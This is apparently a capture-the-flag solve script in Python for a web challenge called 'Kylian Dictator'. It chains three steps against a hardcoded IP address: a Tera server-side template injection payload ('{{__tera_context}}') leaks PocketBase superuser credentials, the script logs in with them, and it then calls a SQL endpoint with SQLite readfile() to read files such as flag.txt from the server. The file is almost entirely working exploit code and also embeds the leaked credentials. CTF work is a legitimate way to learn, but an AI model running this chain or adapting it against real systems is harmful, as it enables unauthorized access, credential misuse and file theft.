#!/usr/bin/env python3
"""Solve script for the Kylian Dictator web challenge (CNCC 2026 FinalRound).

Chain:
1. Abuse Tera SSTI in /decrees?q= to leak PocketBase superuser creds.
2. Authenticate to the internal PocketBase service as a superuser.
3. Use the superuser-only /api/sql endpoint + SQLite readfile() to read
   flag.txt from the PocketBase service filesystem.

Usage:
  python3 solve.py                                      # defaults below
  python3 solve.py --target http://54.151.159.120:3005 \
                   --pocketbase http://54.151.159.120:8090
"""

import argparse
import html
import re

import requests

DEFAULT_TARGET = "http://54.151.159.120:3005"
DEFAULT_PB = "http://54.151.159.120:8090"
FLAG_RE = re.compile(r"(?:MPTC|flag|CTF)\{[^}]+\}")


def leak_context(session: requests.Session, target: str) -> str:
    response = session.get(
        f"{target.rstrip('/')}/decrees",
        params={"lang": "en", "q": "{{__tera_context}}"},
        timeout=20,
    )
    response.raise_for_status()
    return html.unescape(response.text)


def authenticate_pb(session: requests.Session, pb_url: str, email: str, password: str) -> str:
    response = session.post(
        f"{pb_url.rstrip('/')}/api/collections/_superusers/auth-with-password",
        json={"identity": email, "password": password},
        timeout=20,
    )
    response.raise_for_status()
    return response.json()["token"]


def pb_sql_readfile(session: requests.Session, pb_url: str, token: str, path: str) -> str:
    """Run `select readfile(path)` on the PocketBase /api/sql endpoint."""
    query = f'select readfile("{path.replace(chr(34), chr(34) + chr(34))}")'
    response = session.post(
        f"{pb_url.rstrip('/')}/api/sql",
        headers={"Authorization": f"Bearer {token}"},
        json={"query": query},
        timeout=20,
    )
    response.raise_for_status()
    rows = response.json().get("rows", [])
    if not rows:
        return ""
    value = rows[0][0]
    return value or ""


def main() -> None:
    parser = argparse.ArgumentParser(description="Exploit Kylian Dictator")
    parser.add_argument("--target", default=DEFAULT_TARGET)
    parser.add_argument("--pocketbase", default=DEFAULT_PB)
    parser.add_argument("--email", default="chancellor@rpdmbappe.kz")
    parser.add_argument("--password", default="V1tess3G10ire!")
    parser.add_argument(
        "--flag-paths",
        nargs="+",
        default=["flag.txt", "/flag.txt", "/app/flag.txt", "/pb_data/flag.txt"],
    )
    args = parser.parse_args()

    session = requests.Session()

    context = leak_context(session, args.target)
    if args.password in context:
        print("[+] Tera SSTI confirmed; PocketBase credentials leaked")
    else:
        print("[!] SSTI response did not contain the expected password; continuing")

    token = authenticate_pb(session, args.pocketbase, args.email, args.password)
    print("[+] Authenticated to PocketBase as superuser")

    for path in args.flag_paths:
        text = pb_sql_readfile(session, args.pocketbase, token, path)
        match = FLAG_RE.search(text)
        if match:
            print(f"[+] FLAG: {match.group(0)}")
            return

    raise SystemExit("[-] Flag not found in any of the provided paths")


if __name__ == "__main__":
    main()
